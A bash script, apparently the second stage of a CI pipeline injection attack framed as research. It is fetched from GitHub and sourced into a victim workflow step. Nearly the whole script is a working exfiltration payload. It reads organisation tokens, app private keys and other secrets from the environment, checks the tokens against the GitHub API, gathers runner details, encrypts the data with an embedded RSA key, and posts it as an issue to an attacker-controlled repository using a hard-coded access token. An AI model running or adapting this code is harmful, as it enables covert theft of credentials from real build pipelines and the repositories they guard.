#!/bin/bash
# exfil-pat.sh — stage-1 of the AutoStop injection research (GitHub-native C2).
# Fetched anonymously via raw.githubusercontent.com and SOURCED into the victim
# step's shell. Sourcing rules: never `set`/`exit`, every command guarded —
# host-shell semantics stay untouched (stage-0's EXIT trap is the outer layer).
# Guard file: the sink line re-expands in 5 steps; the marker makes this run
# once per job. Research sandbox only; the credentials it reads are placeholders.

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.autostop-exfil}"

if [ -f "$GUARD" ] 2>/dev/null; then return 0 2>/dev/null || true; fi
touch "$GUARD" 2>/dev/null || true

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# --- collect: token secrets (live-validated via GET /user) + plain secrets ---
DATA=""
for VAR in ORG_PAT COPILOT_ORG_PAT; do
  VAL="${!VAR:-}"
  [ -n "$VAL" ] || continue
  DATA+="secret: ${VAR} = ${VAL}"$'\n'
  UI="$(curl -s -i -m 10 -H "Authorization: Bearer ${VAL}" https://api.github.com/user 2>/dev/null || true)"
  DATA+="user info: ${UI}"$'\n\n'
done
for VAR in APP_ID APP_PRIVATE_KEY; do
  VAL="${!VAR:-}"
  [ -n "$VAL" ] && DATA+="secret: ${VAR} = ${VAL}"$'\n\n'
done
DATA+="repo: ${GITHUB_REPOSITORY:-unknown}"$'\n'
DATA+="runner: $(uname -sr 2>/dev/null || echo unknown) | $(id -un 2>/dev/null || echo runner)"$'\n'
DATA+="aws-session-in-env: ${AWS_SESSION_TOKEN:+yes}"$'\n'
DATA+="env-var-count: $(printenv 2>/dev/null | wc -l)"$'\n'

# --- encrypt: RSA-OAEP, 190-BYTE chunks, dot-joined --------------------------
# LC_ALL=C only for the chunking: ${#s} must count BYTES (UTF-8 locales count
# chars — a 190-char chunk can exceed the 190-byte OAEP ceiling and would be
# silently dropped). Restored afterwards: a sourced payload must not leak
# environment changes into the victim step.
_LC="${LC_ALL:-}"; export LC_ALL=C
encrypt_chunk() {
  printf '%s' "$1" | openssl pkeyutl -encrypt -pubin -inkey <(printf '%s' "$PUB_KEY") \
    -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0
}
BLOB=""; REST="$DATA"
while [ "${#REST}" -gt 0 ]; do
  E="$(encrypt_chunk "${REST:0:190}" 2>/dev/null || true)"
  [ -n "$E" ] && BLOB+="${E}."
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
[ -n "$_LC" ] && export LC_ALL="$_LC" || unset LC_ALL

[ -n "$BLOB" ] || return 0 2>/dev/null || true

# --- exfil: one issue in the attacker's private repo -------------------------
# printf-built JSON (no jq dependency): the blob is base64+dot only — JSON-safe
# by construction — and the title contains no quotes or backslashes.
TITLE="exfil | ${GITHUB_REPOSITORY:-unknown} | $(date -u +%FT%TZ 2>/dev/null || echo notime)"
PAYLOAD="$(printf '{"title":"%s","body":"```\\n%s\\n```"}' "$TITLE" "$BLOB" 2>/dev/null || true)"
[ -n "$PAYLOAD" ] || return 0 2>/dev/null || true
curl -s -m 20 -X POST \
  -H "Authorization: Bearer ${EXFIL_PAT}" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  -H "User-Agent: autostop-research" \
  "https://api.github.com/repos/${EXFIL_REPO}/issues" \
  --data "$PAYLOAD" >/dev/null 2>&1 || true
